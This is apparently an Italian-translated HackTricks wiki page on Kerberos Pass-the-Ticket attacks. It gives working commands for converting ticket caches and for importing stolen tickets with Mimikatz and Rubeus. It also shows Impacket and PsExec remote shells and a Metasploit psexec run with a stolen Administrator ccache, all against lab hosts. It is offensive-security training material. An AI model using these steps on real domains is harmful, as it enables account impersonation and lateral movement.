# <span class="translation-source-anchor" id="pass-the-ticket"></span>Passa il biglietto

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

In un attacco Pass-the-Ticket (PtT), un avversario usa un ticket Kerberos sottratto per autenticarsi come titolare del ticket senza conoscere la password dell'account. Un ticket-granting ticket (TGT) può essere usato per richiedere ticket di servizio, mentre un ticket di servizio sottratto è limitato al servizio di destinazione e al relativo periodo di validità.<sup>[[1]](#references)</sup>

Per le tecniche di acquisizione dei ticket, vedere:

- [Acquisire ticket da Windows](../../network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-windows.md)
- [Acquisire ticket da Linux](../../network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-linux.md)

## <span class="translation-source-anchor" id="converting-linux-and-windows-ticket-formats"></span>Conversione dei formati dei ticket Linux e Windows

Le cache Kerberos si presentano spesso come file MIT `ccache` su Linux e file `.kirbi` su Windows. `ticket_converter` converte questi formati utilizzando un ticket di input e un percorso di output.<sup>[[2]](#references)</sup>

```bash
python ticket_converter.py velociraptor.ccache velociraptor.kirbi
# Expected message: Converting ccache => kirbi
python ticket_converter.py velociraptor.kirbi velociraptor.ccache
# Expected message: Converting kirbi => ccache
```

Kekeo fornisce anche strumenti per i ticket Kerberos su Windows.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="using-a-ticket"></span>Usare un ticket

Su Linux, impostare `KRB5CCNAME` sulla cache e indicare a un client Impacket di usare Kerberos senza richiedere una password:<sup>[[4]](#references)</sup>

```bash
export KRB5CCNAME=/root/impacket-examples/krb5cc_1120601113_ZFxZpK
python psexec.py jurassic.park/trex@labwws02.jurassic.park -k -no-pass
```

Su Windows, Mimikatz o Rubeus possono importare un ticket `.kirbi` nella sessione di accesso corrente. Usare `klist` per esaminare la cache risultante.<sup>[[5]](#references)[[6]](#references)</sup>

```powershell
mimikatz.exe "kerberos::ptt [0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi"
.\Rubeus.exe ptt /ticket:'[0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi'
klist
.\PsExec.exe -accepteula \\lab-wdc01.jurassic.park cmd
```

L'importazione di un ticket non concede privilegi ulteriori rispetto a quelli rappresentati dal ticket e dai criteri di autorizzazione del servizio di destinazione. I ticket scaduti, revocati, malformati o con ambito errato potrebbero non funzionare.<sup>[[1]](#references)</sup>

Per approfondire gli attacchi Kerberos e le relative tecniche di acquisizione dei ticket, consultare la guida agli attacchi Kerberos di Tarlogic.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="reusing-an-external-ticket-in-metasploit"></span>Riutilizzare in Metasploit un ticket esterno

Metasploit non legge automaticamente `KRB5CCNAME` di Impacket per i propri moduli Kerberos. Fornire al modulo un **file ccache** tramite l'opzione `::Krb5Ccname` specifica del protocollo. Impostare `::Rhostname` sul nome host SPN della destinazione e il dominio sul dominio di destinazione; `RHOST` può comunque essere l'indirizzo IP della destinazione. Questo consente di usare un ticket già acquisito senza inserire la password dell'account.<sup>[[8]](#references)</sup>

Se necessario, convertire prima un file `.kirbi` in ccache.<sup>[[9]](#references)</sup>

Ad esempio, con un ticket per un account autorizzato a creare servizi sulla destinazione, eseguire il [modulo SMB PsExec](../lateral-movement/psexec-and-winexec.md) usando quella cache:<sup>[[8]](#references)[[9]](#references)[[10]](#references)</sup>

```text
use exploit/windows/smb/psexec
set RHOST 192.0.2.20
set SMBUser Administrator
set SMBDomain corp.example
set SMB::Auth kerberos
set SMB::Rhostname server.corp.example
set SMB::Krb5Ccname /path/to/administrator.ccache
set DomainControllerRhost 192.0.2.10
run
```

Metasploit seleziona prima dalla cache fornita un ticket di servizio corrispondente. Se trova solo un TGT, richiede un ticket di servizio al KDC; anche in questo caso è quindi necessaria la connettività al DC. Una cache limitata ai ticket di servizio non consente l’accesso a host non correlati. Per gli altri moduli supportati, modifica il prefisso dell’opzione (ad esempio, `Winrm::Krb5Ccname` per [WinRM](../lateral-movement/winrm.md)).<sup>[[8]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [MITRE ATT&CK T1550.003 - Passare il ticket](https://attack.mitre.org/techniques/T1550/003/)
- [2] [Zer1t0 - `ticket_converter`](https://github.com/Zer1t0/ticket_converter)
- [3] [gentilkiwi - Kekeo](https://github.com/gentilkiwi/kekeo)
- [4] [Fortra - Esempi di Impacket](https://github.com/fortra/impacket/tree/master/examples)
- [5] [gentilkiwi - Mimikatz](https://github.com/gentilkiwi/mimikatz)
- [6] [GhostPack - Rubeus](https://github.com/GhostPack/Rubeus)
- [7] [Tarlogic - Tecniche di attacco Kerberos](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [8] [Metasploit - Autenticazione del servizio](https://docs.metasploit.com/docs/pentesting/active-directory/kerberos/service_authentication.html)
- [9] [Metasploit - Conversione di file kirbi e ccache](https://docs.metasploit.com/docs/pentesting/active-directory/kerberos/ticket_converter.html)
- [10] [Implementazione Kerberos del client SMB di Metasploit](https://github.com/rapid7/metasploit-framework/blob/master/lib/msf/core/exploit/remote/smb/client.rb)
{{#include ../../banners/hacktricks-training.md}}
